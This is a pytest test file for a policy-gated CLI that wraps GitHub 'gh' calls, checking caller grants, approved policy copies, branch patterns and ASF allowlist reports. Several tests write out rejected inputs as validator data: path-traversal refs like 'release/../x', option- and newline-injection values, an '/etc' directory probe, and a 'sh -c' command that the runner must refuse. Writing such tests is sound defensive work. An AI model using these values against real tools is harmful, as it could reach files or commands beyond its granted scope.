    tmp_path: Path, approved: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    site, policy = _site_policy(tmp_path, monkeypatch, approved)
    (approved / config.approved_copy_name(site)).write_bytes(policy.read_bytes())
    argv = ["--caller", "security-issue-sync", "--policy-from", str(site), "--dry-run"]
    rc = cli.main([*argv, "repo-file", "content/security/json/a.json", "main"], read_only=True)
    assert rc == cli.EXIT_OK
    assert "repos/acme/product-site/contents/content/security/json/a.json" in capsys.readouterr().out


def test_policy_from_refuses_an_unapproved_policy_even_for_a_read(
    tmp_path: Path, approved: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """Even a listed checkout's policy acts only as an approved copy."""
    site, _policy = _site_policy(tmp_path, monkeypatch, approved)
    argv = ["--caller", "security-issue-sync", "--policy-from", str(site), "--dry-run"]
    rc = cli.main([*argv, "repo-tree", "main"], read_only=True)
    assert rc == cli.EXIT_POLICY
    assert "not an approved copy" in capsys.readouterr().err


@pytest.mark.parametrize(
    "spelling",
    [
        pytest.param(["--policy-from", "relative"], id="relative"),
        pytest.param(["--policy-from", "/", "--policy-from=/tmp"], id="twice"),
        pytest.param(["--policy-from", "/", "--config", "/x.toml"], id="with-config"),
    ],
)
def test_policy_from_refusals(spelling: list[str], capsys: pytest.CaptureFixture[str]) -> None:
    rc = cli.main(["--caller", "security-issue-sync", *spelling, "repo-tree", "main"], read_only=True)
    assert rc == cli.EXIT_POLICY
    assert "--policy-from" in capsys.readouterr().err


def test_a_read_cannot_probe_an_unlisted_directory(
    tmp_path: Path, approved: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The read dispatcher is unprompted: only a checkout in the operator's own file is accepted."""
    from vetted_ops import git_ops

    monkeypatch.setattr(git_ops, "approved_dir", lambda: approved)
    for probe in (tmp_path, tmp_path / "missing", Path("/etc")):
        rc = cli.main(
            ["--caller", "security-issue-sync", "--policy-from", str(probe), "repo-tree", "main"],
            read_only=True,
        )
        assert rc == cli.EXIT_POLICY
        assert "is not a checkout your" in capsys.readouterr().err


@pytest.mark.parametrize("operation", ["approval-status", "source", "host-probes"])
def test_policy_from_is_refused_where_it_would_be_ignored(
    operation: str, capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["--policy-from", "/", operation], read_only=True) == cli.EXIT_USAGE
    assert "takes no --policy-from" in capsys.readouterr().err


# --- release branches and the ASF actions allowlist ---------------------------


def test_branch_heads_accepts_slash_and_glob(policy: config.Config) -> None:
    op = ops.resolve("branch-heads")
    assert not op.writes
    params, _ = cli._validate_params(op, ["release/*"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:4] == ["gh", "api", "graphql", "--paginate"]
    assert "owner=acme" in argv and "name=product" in argv
    query = next(a for a in argv if a.startswith("query=")).removeprefix("query=")
    assert 'refPrefix:"refs/heads/"' in query and "after:$endCursor" in query
    assert "mutation" not in query
    _graphql_document(query)
    # The glob never reaches the API: it filters the output.
    assert not any("release/*" in a for a in argv)


@pytest.mark.parametrize("pattern", ["*-stable", "v*", "release*", "branch-*", "*.x", "release/1.x"])
def test_branch_heads_accepts_the_default_release_patterns(policy: config.Config, pattern: str) -> None:
    params, _ = cli._validate_params(ops.resolve("branch-heads"), [pattern], policy)
    assert params == {"pattern": pattern}


@pytest.mark.parametrize(
    "bad", ["release/../x", "..", "-x", "release x", "release:x", "a//b", "release/", "x.lock", "rel\n"]
)
def test_branch_heads_refuses_dotdot(policy: config.Config, bad: str) -> None:
    with pytest.raises(ops.ParamError):
        cli._validate_params(ops.resolve("branch-heads"), [bad], policy)


def test_branch_heads_renders_only_matching_branches() -> None:
    op = ops.resolve("branch-heads")
    assert op.render is not None
    lines = [
        {"name": "main", "sha": "a" * 40, "committed": "2026-12-01T00:00:00Z"},
        {"name": "release/1.x", "sha": "b" * 40, "committed": "2026-06-01T00:00:00Z"},
        {"name": "v2-10-stable", "sha": "c" * 40, "committed": "2025-01-01T00:00:00Z"},
    ]
    raw = "".join(json.dumps(line) + "\n" for line in lines).encode()
    out = op.render(raw, {"pattern": "release*"}).decode().splitlines()
    assert [json.loads(line)["name"] for line in out] == ["release/1.x"]
    assert json.loads(out[0]) == lines[1]
    assert op.render(raw, {"pattern": "*-stable"}).decode().count("\n") == 1
    with pytest.raises(ops.OutputRefused):
        op.render(b"not json\n", {"pattern": "*"})


@pytest.mark.parametrize("operation", ["repo-file-text", "repo-tree"])
def test_repo_file_text_accepts_slash_ref(policy: config.Config, operation: str) -> None:
    op = ops.resolve(operation)
    args = [".github/workflows/ci.yml", "release/1.x"] if operation == "repo-file-text" else ["release/1.x"]
    params, _ = cli._validate_params(op, args, policy)
    assert params["ref"] == "release/1.x"
    for bad in ("release/../x", "release/*", "release x"):
        with pytest.raises(ops.ParamError):
            cli._validate_params(op, [*args[:-1], bad], policy)


def test_asf_allowlist_targets_are_fixed(policy: config.Config) -> None:
    op = ops.resolve("asf-allowlist")
    assert op.params == () and not op.writes
    argv = cli.build_argv(op, {}, policy)
    assert argv == [
        "gh",
        "api",
        "repos/apache/infrastructure-actions/contents/actions.yml",
        "-H",
        "Accept: application/vnd.github.raw",
    ]


def test_asf_allowlist_issues_fixed_issue(policy: config.Config) -> None:
    op = ops.resolve("asf-allowlist-issues")
    assert op.params == () and not op.writes
    argv = cli.build_argv(op, {}, policy)
    assert isinstance(argv, list)
    assert argv[:3] == ["gh", "api", "graphql"]
    query = next(a for a in argv if a.startswith("query=")).removeprefix("query=")
    assert 'repository(owner:"apache",name:"infrastructure-actions")' in query
    assert "issue(number:666)" in query and "subIssues(first:100)" in query
    assert "mutation" not in query and "$" not in query
    _graphql_document(query)
    # Policy repos never reach this read.
    assert not any("acme" in a for a in argv)
    jq = argv[argv.index("--jq") + 1]
    assert 'startswith("<!-- magpie-h-asf-06:")' in jq
    assert "hasNextPage" in jq and "error(" in jq


@pytest.fixture()
def sub_issues(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(ops, "_asf_sub_issue_numbers", lambda: {"1719"})


def _report_body(policy: config.Config, first_line: str) -> Path:
    body = policy.workspace / "asf-report.md"
    body.write_text(f"{first_line}\n`apache/airflow` no longer relies on `*`.\n")
    return body


def test_report_refuses_non_sub_issue(policy: config.Config, sub_issues: None) -> None:
    op = ops.resolve("asf-allowlist-report")
    body = _report_body(policy, "<!-- magpie-h-asf-06: acme/product -->")
    with pytest.raises(ops.ParamError, match="not a current sub-issue"):
        cli._validate_params(op, ["1", str(body)], policy)
    params, _ = cli._validate_params(op, ["1719", str(body)], policy)
    assert params["sub_issue"] == "1719"


def test_report_refuses_when_the_sub_issues_cannot_be_read(
    policy: config.Config, monkeypatch: pytest.MonkeyPatch
) -> None:
    class Done:
        returncode = 1
        stdout = b""

    seen: list[list[str]] = []

    def fake_run(argv: list[str], **_: object) -> Done:
        seen.append(argv)
        return Done()

    monkeypatch.setattr(ops.subprocess, "run", fake_run)
    with pytest.raises(ops.ParamError, match="could not list the sub-issues"):
        ops.asf_sub_issue("1719")
    assert seen == [
        [
            "gh",
            "api",
            "repos/apache/infrastructure-actions/issues/666/sub_issues",
            "--paginate",
            "--jq",
            ".[].number",
        ]
    ]


def _recording_run_gh(
    monkeypatch: pytest.MonkeyPatch, stdout: bytes = b""
) -> list[tuple[list[str], dict[str, object]]]:
    seen: list[tuple[list[str], dict[str, object]]] = []

    def fake_run_gh(argv: list[str], **kwargs: object) -> Any:
        seen.append((argv, kwargs))
        return type("Done", (), {"returncode": 0, "stdout": stdout})()

    monkeypatch.setattr(ops, "run_gh", fake_run_gh)
    return seen


def test_sub_issue_check_runs_through_the_gh_runner(monkeypatch: pytest.MonkeyPatch) -> None:
    """The pre-post check and the operation's own gh call share one runner, so one environment."""
    seen = _recording_run_gh(monkeypatch, b"1719\n")
    assert ops.asf_sub_issue("1719") == "1719"
    assert seen == [
        (
            [
                "gh",
                "api",
                "repos/apache/infrastructure-actions/issues/666/sub_issues",
                "--paginate",
                "--jq",
                ".[].number",
            ],
            {"capture": True, "quiet": True},
        )
    ]


def test_dispatcher_gh_call_runs_through_the_same_runner(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, discovered: Any
) -> None:
    seen = _recording_run_gh(monkeypatch)
    cfg_path = tmp_path / "config.toml"
    workspace = tmp_path / "scratch"
    workspace.mkdir(mode=0o700)
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))
    rc = discovered(cli.main_read, ["--caller", "security-issue-sync", "issue-view", "7"], cfg_path)
    assert rc == cli.EXIT_OK
    assert seen[-1][0][:3] == ["gh", "issue", "view"]


def test_run_gh_runs_gh_only() -> None:
    with pytest.raises(ops.ParamError, match="gh only"):
        ops.run_gh(["sh", "-c", "true"])


def test_report_refuses_wrong_marker(policy: config.Config, sub_issues: None) -> None:
    cfg = dataclasses.replace(policy, upstream_repo="apache/airflow")
    op = ops.resolve("asf-allowlist-report")
    for wrong in (
        "<!-- magpie-h-asf-06: other/repo -->",
        "Some text first",
        " <!-- magpie-h-asf-06: apache/airflow -->",
        "<!-- magpie-h-asf-06: apache/airflow --> trailing",
    ):
        body = _report_body(cfg, wrong)
        with pytest.raises(ops.ParamError, match="first line must be exactly"):
            cli._validate_params(op, ["1719", str(body)], cfg)
    body = _report_body(cfg, "<!-- magpie-h-asf-06: apache/airflow -->")
    _, content = cli._validate_params(op, ["1719", str(body)], cfg)
    assert content is not None and content.startswith(b"<!-- magpie-h-asf-06: apache/airflow -->\n")


def test_report_posts_only_to_infra_repo(policy: config.Config, sub_issues: None) -> None:
    op = ops.resolve("asf-allowlist-report")
    assert op.writes
    body = _report_body(policy, "<!-- magpie-h-asf-06: acme/product -->")
    params, _ = cli._validate_params(op, ["1719", str(body)], policy)
    argv = cli.build_argv(op, params, policy)
    # The body path becomes "-": the dispatcher pipes the validated bytes on stdin.
    assert argv == [
        "gh",
        "issue",
        "comment",
        "1719",
        "--repo",
        "apache/infrastructure-actions",
        "--body-file",
        "-",
    ]


def test_repo_hardening_is_granted_the_branch_and_allowlist_ops() -> None:
    grants = tomllib.loads((Path(cli.__file__).parent / "caller_grants.toml").read_text())["callers"]
    # No hardening step reads tags under the audit's caller, so it is not granted.
    assert "tags" not in grants["repo-hardening-audit"]
    assert {
        "run-list",
        "repo-tree",
        "repo-file-text",
        "branch-heads",
        "asf-allowlist",
        "asf-allowlist-issues",
        "asf-allowlist-report",
    } <= set(grants["repo-hardening-audit"])
    assert {"asf-allowlist", "asf-allowlist-issues"} <= set(grants["repo-hardening-apply"])
    # The report is the audit's alone: apply never posts it.
    assert "asf-allowlist-report" not in grants["repo-hardening-apply"]
